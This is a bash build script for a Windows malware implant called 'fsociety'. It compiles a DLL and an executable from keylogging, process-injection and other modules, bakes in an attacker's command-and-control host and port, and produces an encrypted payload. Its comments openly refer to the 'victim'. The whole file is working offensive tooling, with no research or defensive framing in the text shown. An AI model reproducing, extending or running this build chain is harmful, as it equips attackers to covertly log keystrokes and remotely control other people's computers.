#!/usr/bin/env bash
# Build the Windows payload (fsociety.dll + fsociety.exe + fsociety.enc)
# and embed the C2 address read from .env.
#
# .env stays on the build machine: the victim has nothing to configure. The
# address is passed to the compiler through -DFS_C2_HOST/-DFS_C2_PORT.
#
# Usage:
#   cp .env.example .env   # once, then edit C2_HOST
#   ./scripts/build_payload.sh
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"

if [[ ! -f .env ]]; then
    echo "[!] .env missing: copy .env.example to .env and set C2_HOST/C2_PORT." >&2
    exit 1
fi

set -a
# shellcheck disable=SC1091
source ./.env
set +a

: "${C2_HOST:?C2_HOST missing from .env}"
C2_PORT="${C2_PORT:-4444}"

# Tolerate a .env edited on Windows (CRLF line endings).
C2_HOST="${C2_HOST%$'\r'}"
C2_PORT="${C2_PORT%$'\r'}"

if [[ ! "$C2_PORT" =~ ^[0-9]+$ ]] || (( C2_PORT < 1 || C2_PORT > 65535 )); then
    echo "[!] invalid C2_PORT in .env: $C2_PORT" >&2
    exit 1
fi

CC="${CC:-x86_64-w64-mingw32-gcc}"

SRC=(
    implant/src/main.c
    implant/src/modules/keylog/keylog.c
    implant/src/modules/fivenine/fivenine.c
    implant/src/modules/config/config.c
    implant/src/modules/injection/injection.c
    implant/src/modules/whiterose/whiterose.c
)
INC=(
    -Iimplant/include
    -Iimplant/src
    -Iimplant/src/modules/fivenine
    -Iimplant/src/modules/keylog
    -Iimplant/src/modules/config
    -Iimplant/src/modules/injection
    -Iimplant/src/modules/whiterose
)
LIBS=(-lws2_32 -ladvapi32 -luser32 -lshell32 -lntdll)

# Mandatory flags: see docs/CODE_STANDARDS.md.
STRICT_CFLAGS=(
    -std=c17 -Wall -Wextra -Werror -pedantic
    -Wshadow -Wconversion -Wsign-conversion
    -Wformat=2 -Wundef -Wstrict-prototypes
    -Wvla -Wcast-qual -Wpointer-arith -Wwrite-strings
    -D_WIN32_WINNT=0x0601
)

CFG=(-DFS_C2_HOST="\"${C2_HOST}\"" -DFS_C2_PORT="${C2_PORT}")

echo "[*] embedded C2: ${C2_HOST}:${C2_PORT}"

"$CC" -m64 -shared -DBUILD_DLL "${CFG[@]}" "${STRICT_CFLAGS[@]}" \
    -o fsociety.dll "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"
echo "[+] fsociety.dll"

"$CC" -m64 -mwindows "${CFG[@]}" "${STRICT_CFLAGS[@]}" \
    -o fsociety.exe "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"
echo "[+] fsociety.exe"

python3 encrypt.py
echo "[+] fsociety.enc"
sha256sum fsociety.exe fsociety.enc fsociety.dll
